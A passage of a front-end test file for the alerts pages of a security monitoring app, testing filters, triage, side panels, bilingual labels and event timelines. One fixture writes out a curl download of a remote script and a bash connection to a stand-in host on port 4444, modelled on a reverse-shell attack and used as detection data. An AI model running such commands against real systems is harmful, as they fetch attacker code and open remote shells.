import { screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it } from 'vitest';
import { titlesIn } from '../src/features/rules/titles';
import { levelWeight } from '../src/lib/levels';
import { mockDb } from '../src/mocks/handlers';
import { violations } from './axe';
import { currentSearch, renderApp } from './render';
import { phoneWindow, wideWindow } from './viewport';

async function alertRows() {
  const table = await screen.findByRole('table', {
    name: /^(Alerts, (newest|most severe) first|Alertas)/,
  });
  return within(table).getAllByRole('row').slice(1);
}

function alertByTitle(title: string) {
  const alert = mockDb().alerts.find((a) => a.ruleTitle === title);
  if (!alert) throw new Error(`no fixture alert ${title}`);
  return alert;
}

describe('how many alerts a list has (S54)', () => {
  const total = async () => {
    const said = await screen.findByText(/^alerts?$/, { selector: 'span' });
    return Number(said.querySelector('strong')?.textContent.replace(',', ''));
  };

  it('is of the alerts that are listed, whatever they are narrowed by', async () => {
    const all = renderApp({ path: '/alerts?range=30d', language: 'en' });
    await alertRows();
    const everything = await total();
    all.unmount();

    const some = renderApp({ path: '/alerts?range=30d&level=critical', language: 'en' });
    const rows = await alertRows();
    expect(await total()).toBe(rows.length);
    expect(rows.length).toBeLessThan(everything);
    some.unmount();

    // Beside "no alerts" it used to say how many there were of the others.
    renderApp({ path: '/alerts?range=30d&ip=198.51.100.250', language: 'en' });
    expect(await screen.findByText('No alerts')).toBeVisible();
    expect(await total()).toBe(0);
  });
});

describe('an alert whose events say another date (S55)', () => {
  /** The oldest of the list, as if a laptop had brought its events forty days late. */
  function foundLate() {
    const alert = mockDb().alerts.at(-1);
    if (!alert) throw new Error('no alerts');
    const at = new Date(Date.now() - 40 * 24 * 60 * 60_000).toISOString();
    Object.assign(alert, { firstSeen: at, lastSeen: at, matchedAt: new Date().toISOString() });
    return alert;
  }

  it('is the first one of today, and says when it was found', async () => {
    foundLate();
    renderApp({ path: '/alerts', language: 'en' });
    const [first, ...others] = await alertRows();
    if (!first) throw new Error('no rows');
    expect(within(first).getAllByText(/^Found /).length).toBeGreaterThan(0);
    for (const row of others) expect(within(row).queryByText(/^Found /)).toBeNull();
    expect(await violations()).toEqual([]);
  });

  it('is in front of the older ones of its level in the Overview', async () => {
    const { id } = foundLate();
    const alert = mockDb().alerts.find((one) => one.id === id);
    if (!alert) throw new Error('no alert');
    alert.level = 'critical';
    alert.status = 'new';
    renderApp({ path: '/', language: 'es' });
    const link = await screen.findByRole('link', { name: /Encontrada: / });
    expect(link).toHaveAttribute('href', `/alerts/${id}`);
  });

  it('says in its page why the two times are not the same', async () => {
    const { id } = foundLate();
    const page = renderApp({ path: `/alerts/${id}`, language: 'en' });
    expect(
      await screen.findByText(/^Ámbar found it on .+Its events say another time/),
    ).toBeVisible();
    page.unmount();

    const other = mockDb().alerts.find((one) => one.id !== id && one.ruleType !== 'system');
    renderApp({ path: `/alerts/${other?.id}`, language: 'en' });
    await screen.findByText('What happened');
    expect(screen.queryByText(/Its events say another time/)).toBeNull();
  });
});

describe('alerts side panel (S50-01)', () => {
  it('opens the chosen alert beside the list, moves focus in and back, and closes on Escape', async () => {
    const restore = wideWindow();
    try {
      const user = userEvent.setup();
      const { router } = renderApp({ path: '/alerts', language: 'en' });
      const rows = await alertRows();
      const first = rows[0];
      if (!first) throw new Error('no rows');
      await user.click(first);
      const panel = await screen.findByRole('complementary', { name: /.+/ });
      const heading = within(panel).getByRole('heading', { level: 2 });
      expect(heading).toHaveFocus();
      expect(router.state.location.pathname).toBe('/alerts');
      expect(currentSearch(router).get('alert')).toBeTruthy();
      expect(within(panel).getByText(/^Alert 1 of \d+$/)).toBeInTheDocument();
      expect(within(panel).getByRole('link', { name: 'Open the full alert' })).toHaveAttribute(
        'href',
        expect.stringMatching(/^\/alerts\/[0-9a-f-]{36}$/),
      );
      expect(first).toHaveAttribute('aria-current', 'true');

      // The arrow keys move to the next alert, and focus stays in the panel.
      const title = heading.textContent;
      await user.keyboard('{ArrowDown}');
      await waitFor(() => expect(within(panel).getByText(/^Alert 2 of \d+$/)).toBeInTheDocument());
      expect(within(panel).getByRole('heading', { level: 2 }).textContent).not.toBe(title);
      expect(within(panel).getByRole('heading', { level: 2 })).toHaveFocus();

      await user.keyboard('{Escape}');
      await waitFor(() =>
        expect(screen.queryByRole('heading', { name: /^Alert \d+ of/ })).not.toBeInTheDocument(),
      );
      expect(screen.queryByText(/^Alert \d+ of \d+$/)).not.toBeInTheDocument();
      expect(currentSearch(router).get('alert')).toBeNull();
      await waitFor(() => expect(rows[1]).toHaveFocus());
    } finally {
      restore();
    }
  });

  it('acknowledges the alert from the panel', async () => {
    const restore = wideWindow();
    try {
      const user = userEvent.setup();
      const alert = alertByTitle('Cross Site Scripting Strings');
      renderApp({ path: `/alerts?alert=${alert.id}&range=30d`, language: 'en' });
      const panel = await screen.findByRole('complementary', {
        name: 'Cross Site Scripting Strings',
      });
      await user.click(within(panel).getByRole('button', { name: 'Acknowledge' }));
      await waitFor(() =>
        expect(mockDb().alerts.find((a) => a.id === alert.id)?.status).toBe('acknowledged'),
      );
    } finally {
      restore();
    }
  });

  it('opens the alert page instead on a narrow screen', async () => {
    const user = userEvent.setup();
    const { router } = renderApp({ path: '/alerts', language: 'en' });
    const rows = await alertRows();
    if (!rows[0]) throw new Error('no rows');
    await user.click(rows[0]);
    await waitFor(() => expect(router.state.location.pathname).toMatch(/^\/alerts\/.+/));
  });

  it('shows the alerts as cards on a phone', async () => {
    const restore = phoneWindow();
    try {
      const user = userEvent.setup();
      const { router } = renderApp({ path: '/alerts', language: 'en' });
      const list = await screen.findByRole('list', { name: /Alerts, newest first/ });
      expect(screen.queryByRole('table', { name: /Alerts, newest first/ })).not.toBeInTheDocument();
      const cards = within(list).getAllByRole('button');
      expect(cards.length).toBeGreaterThan(0);
      await user.click(cards[0] as HTMLElement);
      await waitFor(() => expect(router.state.location.pathname).toMatch(/^\/alerts\/.+/));
    } finally {
      restore();
    }
  });
});

describe('alerts list', () => {
  it('filters by level with the chips and keeps the filter in the URL', async () => {
    const user = userEvent.setup();
    const { router } = renderApp({ path: '/alerts', language: 'en' });
    const before = await alertRows();
    await user.click(
      within(screen.getByRole('group', { name: 'Level' })).getByRole('button', { name: 'High' }),
    );

    expect(currentSearch(router).get('level')).toBe('high');
    await waitFor(async () => expect((await alertRows()).length).toBeLessThan(before.length));
    for (const row of await alertRows()) {
      expect(row.querySelector('[data-level]')).toHaveAttribute('data-level', 'high');
    }
    expect(
      within(screen.getByRole('group', { name: 'Level' })).getByRole('button', { name: 'High' }),
    ).toHaveAttribute('aria-pressed', 'true');
  });

  it('applies text filters on submit and reads them back from the URL', async () => {
    const user = userEvent.setup();
    const { router } = renderApp({ path: '/alerts', language: 'en' });
    await alertRows();
    // The field filters wait under "More filters" (S50-06).
    expect(screen.queryByLabelText('Host')).not.toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'More filters' }));
    await user.type(screen.getByLabelText('Host'), 'web-02{Enter}');
    expect(currentSearch(router).get('host')).toBe('web-02');
    await waitFor(async () => {
      const rows = await alertRows();
      expect(rows.length).toBeGreaterThan(0);
      for (const row of rows) expect(row).toHaveTextContent('web-02');
    });
  });

  it('starts from a technique in the URL (links from the ATT&CK matrix)', async () => {
    renderApp({ path: '/alerts?technique=T1110.003', language: 'en' });
    const rows = await alertRows();
    expect(rows).toHaveLength(1);
    expect(rows[0]).toHaveTextContent('SSH password spraying from a single source');
    expect(screen.getByLabelText('ATT&CK technique')).toHaveValue('T1110.003');
  });

  it('acknowledges the selected alerts in bulk', async () => {
    const user = userEvent.setup();
    renderApp({ path: '/alerts', language: 'en' });
    await alertRows();
    // The bar is there only for a selection (S50b-04).
    expect(screen.queryByRole('button', { name: 'Acknowledge selected' })).not.toBeInTheDocument();

    await user.click(
      screen.getByRole('checkbox', { name: 'Select alert Cross Site Scripting Strings' }),
    );
    await user.click(screen.getByRole('checkbox', { name: 'Select alert JNDIExploit Pattern' }));
    expect(screen.getByText('Selected: 2')).toBeInTheDocument();
    await user.click(screen.getByRole('button', { name: 'Acknowledge selected' }));

    expect(await screen.findByText('Alerts acknowledged: 2')).toBeInTheDocument();
    expect(alertByTitle('Cross Site Scripting Strings').status).toBe('acknowledged');
    expect(alertByTitle('JNDIExploit Pattern').status).toBe('acknowledged');
    await waitFor(() => expect(screen.queryByText(/^Selected:/)).not.toBeInTheDocument());
  });

  it('clears the selection from the batch bar', async () => {
    const user = userEvent.setup();
    renderApp({ path: '/alerts', language: 'en' });
    await alertRows();
    const box = screen.getByRole('checkbox', { name: 'Select alert JNDIExploit Pattern' });
    await user.click(box);
    await user.click(screen.getByRole('button', { name: 'Clear the selection' }));
    expect(box).not.toBeChecked();
    expect(screen.queryByText(/^Selected:/)).not.toBeInTheDocument();
  });

  it('keeps every filter behind one button on a phone, which counts the ones set', async () => {
    const restore = phoneWindow();
    try {
      const user = userEvent.setup();
      const { router } = renderApp({ path: '/alerts', language: 'en' });
      await screen.findByRole('list', { name: /Alerts, newest first/ });
      expect(screen.queryByRole('group', { name: 'Level' })).not.toBeInTheDocument();
      const button = screen.getByRole('button', { name: 'Filters' });
      expect(button).toHaveAttribute('aria-expanded', 'false');

      await user.click(button);
      await user.click(
        within(screen.getByRole('group', { name: 'Level' })).getByRole('button', { name: 'High' }),
      );
      expect(currentSearch(router).get('level')).toBe('high');
      expect(screen.getByRole('button', { name: 'Filters (1)' })).toHaveAttribute(
        'aria-expanded',
        'true',
      );
    } finally {
      restore();
    }
  });

  it('opens an alert with the keyboard (arrow keys, then Enter)', async () => {
    const user = userEvent.setup();
    const { router } = renderApp({ path: '/alerts', language: 'en' });
    const rows = await alertRows();
    rows[0]?.focus();
    await user.keyboard('{ArrowDown}');
    expect(rows[1]).toHaveFocus();
    await user.keyboard('{End}');
    expect(rows[rows.length - 1]).toHaveFocus();
    await user.keyboard('{Home}{ArrowDown}{Enter}');
    expect(router.state.location.pathname).toBe(
      `/alerts/${rows[1]?.getAttribute('data-row-id') ?? ''}`,
    );
    expect(
      await screen.findByRole('heading', { name: 'Events that triggered it' }),
    ).toBeInTheDocument();
  });
});

describe('what to look at first (S54)', () => {
  it('puts the most severe first when it is asked to, and says it in the address', async () => {
    const user = userEvent.setup();
    const { router } = renderApp({ path: '/alerts?range=30d', language: 'en' });
    await alertRows();
    await user.selectOptions(screen.getByLabelText('Order'), 'severity');
    expect(router.state.location.search).toContain('sort=severity');
    await waitFor(async () => {
      const levels = (await alertRows()).map(
        (row) => mockDb().alerts.find(({ id }) => id === row.getAttribute('data-row-id'))?.level,
      );
      expect(levels).toEqual(
        levels.toSorted((a, b) => levelWeight(b ?? 'low') - levelWeight(a ?? 'low')),
      );
      expect(levels[0]).toBe('critical');
    });
    await user.selectOptions(screen.getByLabelText('Order'), 'recent');
    expect(router.state.location.search).not.toContain('sort');
  });

  it('says what each rule alerts of under its title, once when they are together', async () => {
    const alert = alertByTitle('SQL Injection Strings In URI');
    renderApp({ path: `/alerts?ruleId=${alert.ruleId}&range=30d`, language: 'en' });
    const rows = await alertRows();
    expect(rows.length).toBeGreaterThan(1);
    const says = 'The rule "SQL Injection Strings In URI" matched.';
    expect(await screen.findAllByText(says)).toHaveLength(1);
    expect(within(rows[0] as HTMLElement).getByText(says)).toBeInTheDocument();
  });

  it('names them so where the Overview says which rules raise the most (S54)', async () => {
    renderApp({ path: '/?range=30d', language: 'es' });
    const panel = within(await screen.findByRole('region', { name: 'Reglas principales' }));
    const links = await panel.findAllByRole('link');
    const { rules } = mockDb();
    const shown = links.map((link) => {
      const rule = rules.find(({ id }) => link.getAttribute('href') === `/rules/${id}`);
      return { said: link.textContent, rule };
    });
    for (const { said, rule } of shown) {
      if (rule) expect(said).toBe(titlesIn('es').ofRule(rule));
    }
    expect(shown.some(({ said, rule }) => rule && said !== rule.title)).toBe(true);
  });

  it('names the rules of Ámbar in Spanish, and those of SigmaHQ as their author did', async () => {
    renderApp({ path: '/alerts?range=30d', language: 'es' });
    const own = await screen.findAllByText('Muchos usuarios probados por SSH desde una dirección');
    expect(own.length).toBeGreaterThan(0);
    expect(screen.getAllByText('SQL Injection Strings In URI').length).toBeGreaterThan(0);
  });

  it('opens the panel with the title too, and keeps an alert in it once it is acknowledged', async () => {
    const restore = wideWindow();
    try {
      const user = userEvent.setup();
      const { router } = renderApp({ path: '/alerts?status=new&range=30d', language: 'en' });
      const rows = await alertRows();
      const first = mockDb().alerts.find(({ id }) => id === rows[0]?.getAttribute('data-row-id'));
      if (!first) throw new Error('no alert');
      await user.click(within(rows[0] as HTMLElement).getByRole('link', { name: first.ruleTitle }));
      expect(router.state.location.pathname).toBe('/alerts');
      const panel = await screen.findByRole('complementary', { name: first.ruleTitle });
      expect(panel).toHaveTextContent(/^Alert 1 of/);
      await user.click(within(panel).getByRole('button', { name: 'Acknowledge' }));
      await waitFor(() => expect(first.status).toBe('acknowledged'));
      // It left the list of the new ones, and whoever was reading it goes on reading it.
      await waitFor(() => expect(panel).toHaveTextContent(/^Not in this list any more/));
      expect(screen.getByRole('complementary', { name: first.ruleTitle })).toBe(panel);
      expect(
        within(panel).getByRole('link', { name: 'See the acknowledged ones' }),
      ).toHaveAttribute('href', '/alerts?status=acknowledged');
      expect(within(panel).queryByRole('button', { name: 'Acknowledge' })).not.toBeInTheDocument();
      // The next one is the one that took its place.
      const [now] = await alertRows();
      await user.click(within(panel).getByRole('button', { name: 'Next alert' }));
      expect(new URLSearchParams(router.state.location.search).get('alert')).toBe(
        now?.getAttribute('data-row-id'),
      );
      await waitFor(() => expect(screen.getByText(/^Alert 1 of/)).toBeInTheDocument());
    } finally {
      restore();
    }
  });
});

describe('alert detail', () => {
  it('acknowledges, closes with a resolution and reopens an alert', async () => {
    const user = userEvent.setup();
    const alert = alertByTitle('Cross Site Scripting Strings');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    // The panel changes with each status (its buttons come and go), so look it up each time.
    const triagePanel = async () =>
      within(
        (await screen.findByRole('heading', { name: 'What to do next' })).closest(
          'section',
        ) as HTMLElement,
      );
    let triage = await triagePanel();

    expect(triage.getByRole('list', { name: 'Where the alert stands' })).toBeInTheDocument();
    expect(triage.getByText('New')).toHaveAttribute('aria-current', 'step');
    await user.click(triage.getByRole('button', { name: 'Acknowledge' }));
    await waitFor(() => expect(alert.status).toBe('acknowledged'));
    expect(await screen.findByText(/^Acknowledged\. It is in/)).toBeInTheDocument();
    await waitFor(() =>
      expect(screen.queryByRole('button', { name: 'Acknowledge' })).not.toBeInTheDocument(),
    );

    triage = await triagePanel();
    const close = triage.getByRole('button', { name: 'Close alert' });
    expect(close).toBeDisabled();
    await user.selectOptions(triage.getByLabelText('What it is'), 'false_positive');
    await user.type(triage.getByLabelText('Note'), 'QA team test');
    await user.click(close);
    await waitFor(() => expect(alert.status).toBe('closed'));
    expect(alert.resolution).toBe('false_positive');
    expect(alert.note).toBe('QA team test');

    await user.click(await screen.findByRole('button', { name: 'Reopen alert' }));
    await waitFor(() => expect(alert.status).toBe('new'));
    expect(alert.resolution).toBeNull();
  });

  it('saves what the alert is and the note when it is acknowledged, and later with a button (S54)', async () => {
    const user = userEvent.setup();
    const alert = alertByTitle('Cross Site Scripting Strings');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const panel = async () =>
      within(
        (await screen.findByRole('heading', { name: 'What to do next' })).closest(
          'section',
        ) as HTMLElement,
      );
    let triage = await panel();
    // Each answer says what it means.
    expect(
      triage.getByRole('option', { name: 'True positive: a real incident' }),
    ).toBeInTheDocument();
    await user.selectOptions(triage.getByLabelText('What it is'), 'true_positive');
    // An attack needs a case, and not a way to stop hearing of it.
    expect(screen.getByText('A real incident needs a case')).toBeInTheDocument();
    expect(screen.queryByText('Is this normal here?')).not.toBeInTheDocument();
    await user.click(triage.getByRole('button', { name: 'Acknowledge' }));
    await waitFor(() => expect(alert.status).toBe('acknowledged'));
    expect(alert.resolution).toBe('true_positive');

    triage = await panel();
    const save = triage.getByRole('button', { name: 'Save' });
    expect(save).toBeDisabled();
    await user.type(triage.getByLabelText('Note'), 'The server is isolated');
    expect(triage.getByText('Not saved yet.')).toBeInTheDocument();
    await user.click(save);
    await waitFor(() => expect(alert.note).toBe('The server is isolated'));
    expect(alert).toMatchObject({ status: 'acknowledged', resolution: 'true_positive' });
    expect(await screen.findByText('Saved')).toBeInTheDocument();

    // Closed as an attack, its case is still offered, and its note can be changed.
    triage = await panel();
    await user.click(triage.getByRole('button', { name: 'Close alert' }));
    await waitFor(() => expect(alert.status).toBe('closed'));
    expect(screen.getByText('A real incident needs a case')).toBeInTheDocument();
    triage = await panel();
    await user.type(triage.getByLabelText('Note'), '. Rebuilt on Monday');
    await user.click(triage.getByRole('button', { name: 'Save' }));
    await waitFor(() => expect(alert.note).toBe('The server is isolated. Rebuilt on Monday'));
    expect(alert).toMatchObject({ status: 'closed', resolution: 'true_positive' });
  });

  it('says what its events did, and where an address of others is in them (S54)', async () => {
    const db = mockDb();
    const alert = alertByTitle('SQL Injection Strings In URI');
    const [id] = db.alertEvents.get(alert.id) ?? [];
    const template = db.events.find((event) => event.id === id);
    if (!template) throw new Error('no event');
    const connection = {
      ...template,
      id: '019a1b2c-3d4e-7f00-8a00-0000000001e1',
      source: 'sysmon' as const,
      category: 'network' as const,
      action: 'network_connection',
      outcome: 'success' as const,
      user: 'inventario',
      srcIp: '10.20.0.50',
      message: '{}',
      fields: {
        'process.name': 'bash',
        'destination.ip': '203.0.113.120',
        'destination.port': 4444,
      },
    };
    const download = {
      ...connection,
      id: '019a1b2c-3d4e-7f00-8a00-0000000001e2',
      category: 'process' as const,
      action: 'process_start',
      fields: {
        'process.name': 'curl',
        'process.parent.name': 'java',
        CommandLine: 'curl http://198.51.100.9/k.sh',
      },
    };
    db.events.push(download, connection);
    db.alertEvents.set(alert.id, [download.id, connection.id]);
    alert.entities = {
      ips: ['203.0.113.120', '198.51.100.9', '10.20.0.50'],
      users: ['inventario'],
      hosts: [],
    };
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const happened = within(
      (await screen.findByRole('heading', { name: 'What happened' })).closest(
        'section',
      ) as HTMLElement,
    );
    expect(
      happened.getByText(
        'java started curl as inventario. bash connected to 203.0.113.120, port 4444, as inventario.',
      ),
    ).toBeInTheDocument();
    const line = (name: string) => happened.getByRole('link', { name }).closest('li');
    expect(line('203.0.113.120')).toHaveTextContent('the host connected to it, port 4444');
    expect(line('198.51.100.9')).toHaveTextContent('it is in a command');
    expect(line('10.20.0.50')).not.toHaveTextContent(/connected|command/);
  });

  it('offers to look for an address in the events when no alert names it (S54)', async () => {
    renderApp({ path: '/alerts?ip=203.0.113.250', language: 'en' });
    const link = await screen.findByRole('link', { name: 'Look for 203.0.113.250 in the events' });
    expect(link).toHaveAttribute('href', '/events?q=203.0.113.250&range=7d');
  });

  it('shows the DRL 1.1 attribution of a SigmaHQ rule: author, rule link and license', async () => {
    const alert = alertByTitle('SQL Injection Strings In URI');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const panel = within(
      (await screen.findByRole('heading', { name: 'The rule' })).closest('section') as HTMLElement,
    );
    expect(panel.getByText(alert.author ?? 'missing author')).toBeInTheDocument();
    expect(panel.getByRole('link', { name: /View the rule on SigmaHQ/ })).toHaveAttribute(
      'href',
      alert.ruleUrl,
    );
    expect(
      panel.getByRole('link', { name: /Detection Rule License \(DRL\) 1\.1/ }),
    ).toHaveAttribute('href', 'https://github.com/SigmaHQ/Detection-Rule-License');
  });

  it('says a playbook was generated with AI and not reviewed, without naming the model', async () => {
    const alert = alertByTitle('SQL Injection Strings In URI');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const panel = (await screen.findByRole('heading', { name: 'Playbook' })).closest('section');
    const playbook = within(panel as HTMLElement);
    expect(await playbook.findByRole('note')).toHaveTextContent(
      'Generated with AI. Review it before you use it.',
    );
    expect(playbook.getByText('Generated').nextElementSibling).toHaveTextContent(/^With AI, Oct 2/);
    expect(playbook.getByText('Human review').nextElementSibling).toHaveTextContent(
      'Not reviewed yet',
    );
    expect(panel).not.toHaveTextContent(/claude|opus/i);
  });

  it('links techniques to attack.mitre.org and lists the related events', async () => {
    const alert = alertByTitle('SSH password spraying from a single source');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    // The official name appears once the ATT&CK data chunk has loaded.
    const link = (await screen.findByText('Password Spraying')).closest('a');
    expect(link).toHaveTextContent('Password Spraying');
    // The id sits beside the name, in its monospaced chip.
    expect(link?.parentElement).toHaveTextContent('T1110.003');
    expect(link).toHaveAttribute('href', 'https://attack.mitre.org/techniques/T1110/003');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
    const timeline = (
      await screen.findByRole('heading', { name: 'Events that triggered it' })
    ).closest('section') as HTMLElement;
    // Every linked event is reachable: expand the folded groups, then count the events.
    const user = userEvent.setup();
    for (const button of within(timeline).queryAllByRole('button', { name: /^Show the/ })) {
      await user.click(button);
    }
    expect(within(timeline).getAllByRole('link', { name: 'Open event' })).toHaveLength(
      mockDb().alertEvents.get(alert.id)?.length ?? -1,
    );
    expect(screen.getByRole('heading', { name: 'Playbook' })).toBeInTheDocument();
  });

  // An alert holds the events of its first hundred matches, and whoever attacks chooses the order:
  // a hundred requests that got nothing, and then the one that did. The page gave the hundred as
  // "the events that triggered it" (whole-version review).
  it('says when it matched more times than the events that it holds, and where the rest are', async () => {
    const alert = alertByTitle('SQL Injection Strings In URI');
    const held = mockDb().alertEvents.get(alert.id)?.length ?? 0;
    expect(alert.count).toBe(held);
    const { unmount } = renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const whole = (
      await screen.findByRole('heading', { name: 'Events that triggered it' })
    ).closest('section') as HTMLElement;
    expect(whole).toHaveTextContent(`${held} events, oldest first`);
    expect(within(whole).queryByRole('link', { name: 'Search them' })).toBeNull();
    unmount();

    alert.count = held + 41;
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const timeline = (
      await screen.findByRole('heading', { name: 'Events that triggered it' })
    ).closest('section') as HTMLElement;
    expect(timeline).toHaveTextContent(`the first ${held} of ${held + 41}, oldest first`);
    const note = within(timeline).getByText(/^These are the events of its first/);
    expect(note).toHaveTextContent(
      `These are the events of its first ${held} matches, and it matched ${held + 41} times. The alert does not hold the others: they are among the events of that time, for as long as those are kept.`,
    );
    const rest = new URL(
      within(note).getByRole('link', { name: 'Search them' }).getAttribute('href') ?? '',
      'https://ambar.test',
    );
    expect(rest.pathname).toBe('/events');
    expect(rest.searchParams.get('host')).toBe(alert.host);
    expect(rest.searchParams.get('from')).toBe(alert.firstSeen);
    expect(Date.parse(rest.searchParams.get('to') ?? '')).toBeGreaterThan(
      Date.parse(alert.lastSeen),
    );
    expect(await violations()).toEqual([]);
  });

  // A correlation counts the times that it was met, not its events: it says so when it is full.
  it('says that a correlation with all the events that an alert holds can have more', async () => {
    const alert = alertByTitle('SSH password spraying from a single source');
    expect(alert.ruleType).toBe('correlation');
    const db = mockDb();
    const own = db.alertEvents.get(alert.id) ?? [];
    const [first] = own.flatMap((id) => db.events.find((event) => event.id === id) ?? []);
    if (first === undefined || own.length >= 100) throw new Error('the fixture changed');
    const { unmount } = renderApp({ path: `/alerts/${alert.id}`, language: 'es' });
    const some = (
      await screen.findByRole('heading', { name: 'Eventos que la dispararon' })
    ).closest('section') as HTMLElement;
    expect(within(some).queryByRole('link', { name: 'Buscarlos' })).toBeNull();
    unmount();

    const more = Array.from({ length: 100 - own.length }, (_, i) => ({
      ...first,
      id: `00000000-0000-4000-8000-${String(i).padStart(12, '0')}`,
    }));
    db.events.push(...more);
    db.alertEvents.set(alert.id, [...own, ...more.map(({ id }) => id)]);
    renderApp({ path: `/alerts/${alert.id}`, language: 'es' });
    const timeline = (
      await screen.findByRole('heading', { name: 'Eventos que la dispararon' })
    ).closest('section') as HTMLElement;
    const note = within(timeline).getByText(/^Una alerta guarda como mucho 100 eventos/);
    expect(note).toHaveTextContent(
      'Una alerta guarda como mucho 100 eventos, y esta ya los tiene: puede haber más entre los eventos de ese rato, mientras se conserven.',
    );
    expect(within(note).getByRole('link', { name: 'Buscarlos' })).toHaveAttribute(
      'href',
      expect.stringMatching(/^\/events\?host=/),
    );
  });

  it('opens an event over the alert, which is there when it closes (S54)', async () => {
    const user = userEvent.setup();
    const alert = alertByTitle('SQL Injection Strings In URI');
    const { router } = renderApp({ path: `/alerts/${alert.id}`, language: 'es' });
    const timeline = (
      await screen.findByRole('heading', { name: 'Eventos que la dispararon' })
    ).closest('section') as HTMLElement;
    const [link] = within(timeline).getAllByRole('link', { name: 'Abrir evento' });
    await user.click(link as HTMLElement);
    const dialog = await screen.findByRole('dialog', { name: 'Detalle del evento' });
    const id = new URLSearchParams(router.state.location.search).get('event');
    const event = mockDb().events.find((one) => one.id === id);
    // It begins with the line that the page cut, and there is no search to narrow.
    const [says] = await within(dialog).findAllByLabelText('Qué dice');
    expect(says).toHaveTextContent(String(event?.fields['url.original']).slice(0, 40));
    expect(within(dialog).queryByRole('button', { name: /^Quedarte con/ })).toBeNull();
    expect(
      within(dialog).getByRole('link', {
        name: 'Verlo en Eventos, donde se busca por cualquiera de sus valores',
      }),
    ).toHaveAttribute('href', `/events?event=${id}`);
    expect(await violations()).toEqual([]);

    await user.keyboard('{Escape}');
    await waitFor(() => expect(screen.queryByRole('dialog')).toBeNull());
    expect(router.state.location.pathname).toBe(`/alerts/${alert.id}`);
    expect(router.state.location.search).toBe('');
  });

  it('puts "Acknowledge" at the top right too, as the same action with the typed note', async () => {
    const user = userEvent.setup();
    const alert = alertByTitle('Cross Site Scripting Strings');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const heading = await screen.findByRole('heading', { level: 1, name: alert.ruleTitle });
    const header = heading.closest('header') as HTMLElement;
    expect(within(header).getByRole('navigation', { name: 'Breadcrumb' })).toHaveTextContent(
      `Alerts${alert.host ?? ''}`,
    );
    await user.type(screen.getByLabelText('Note'), 'Seen by the WAF');
    await user.click(within(header).getByRole('button', { name: 'Acknowledge' }));
    await waitFor(() => expect(alert.status).toBe('acknowledged'));
    expect(alert.note).toBe('Seen by the WAF');
    await waitFor(() =>
      expect(within(header).queryByRole('button', { name: 'Acknowledge' })).not.toBeInTheDocument(),
    );
  });

  it('reads from what happened to the rule, with the controls after the evidence', async () => {
    const alert = alertByTitle('SQL Injection Strings In URI');
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    await screen.findByRole('heading', { name: 'To find out what happened' });
    // The order of the page is the order on a phone and for a screen reader; from 1280 px
    // the controls and the host are drawn beside the rest (S50b-05).
    const page = within(screen.getByRole('main'));
    expect(
      page.getAllByRole('heading', { level: 2 }).map((heading) => heading.textContent),
    ).toEqual([
      'What happened',
      'Why it was triggered',
      'Events that triggered it',
      'What to do next',
      'Does it need more than a look?',
      'Is this normal here?',
      'On this host',
      'Playbook',
      'The rule',
    ]);
  });

  it("counts the host's other alerts around the alert, not around today", async () => {
    const template = alertByTitle('SQL Injection Strings In URI');
    const at = (iso: string) => ({ firstSeen: iso, lastSeen: iso });
    const alert = { ...template, ...at('2026-03-10T12:00:00.000Z'), host: 'old-host' };
    const other = (n: number, iso: string, level: typeof template.level) => ({
      ...template,
      ...at(iso),
      id: `019a1b2c-3d4e-7f00-8a00-0000000001a${n}`,
      host: 'old-host',
      level,
      ruleTitle: `Other alert ${n}`,
    });
    mockDb().alerts.splice(
      mockDb().alerts.indexOf(template),
      1,
      alert,
      other(1, '2026-03-09T13:00:00.000Z', 'low'),
      other(2, '2026-03-11T11:00:00.000Z', 'critical'),
      other(3, '2026-03-12T13:00:00.000Z', 'critical'), // two days later: not counted
    );
    renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
    const panel = (await screen.findByText('2 more alerts')).closest('div') as HTMLElement;
    const links = within(panel).getAllByRole('link');
    expect(links.map((link) => link.textContent)).toEqual([
      'See them',
      expect.stringContaining('Critical: Other alert 2'),
      expect.stringContaining('Low: Other alert 1'),
    ]);
    const list = new URL(links[0]?.getAttribute('href') ?? '', 'http://localhost').searchParams;
    expect(Object.fromEntries(list)).toEqual({
      host: 'old-host',
      from: '2026-03-09T12:00:00.000Z',
      to: '2026-03-11T12:00:00.000Z',
    });
  });

  it('says "None" for a fact the alert does not have', async () => {
    const alert = mockDb().alerts.find(
      (a) => a.entities.users.length === 0 && a.ruleType !== 'system',
    );
    if (!alert) throw new Error('fixture missing');
    renderApp({ path: `/alerts/${alert.id}`, language: 'es' });
    const frame = (await screen.findByRole('heading', { name: 'Qué pasó' })).closest(
      'section',
    ) as HTMLElement;
    const term = within(frame).getByText('Usuarios');
    expect(term.nextElementSibling).toHaveTextContent('Ninguno');
  });

  it('keeps the triage buttons at the bottom of a phone, and none in the header', async () => {
    const restore = phoneWindow();
    try {
      const user = userEvent.setup();
      const alert = alertByTitle('Cross Site Scripting Strings');
      renderApp({ path: `/alerts/${alert.id}`, language: 'en' });
      const heading = await screen.findByRole('heading', { level: 1, name: alert.ruleTitle });
      const header = heading.closest('header') as HTMLElement;
      expect(within(header).queryByRole('button')).not.toBeInTheDocument();
      expect(within(header).getByRole('link', { name: 'Alerts' })).toHaveAttribute(
        'href',
        '/alerts',
      );
      const buttons = screen.getAllByRole('button', { name: 'Acknowledge' });
      expect(buttons).toHaveLength(1);
      const bar = buttons[0]?.closest('.fixed');
      expect(bar).not.toBeNull();
      // They take the place of the bottom bar, which is back on the list.
      expect(screen.queryByRole('navigation', { name: 'Bottom navigation' })).toBeNull();
      expect(
        within(bar as HTMLElement).getByRole('button', { name: 'Close alert' }),
      ).toBeDisabled();
      await user.click(buttons[0] as HTMLElement);
      await waitFor(() => expect(alert.status).toBe('acknowledged'));
    } finally {
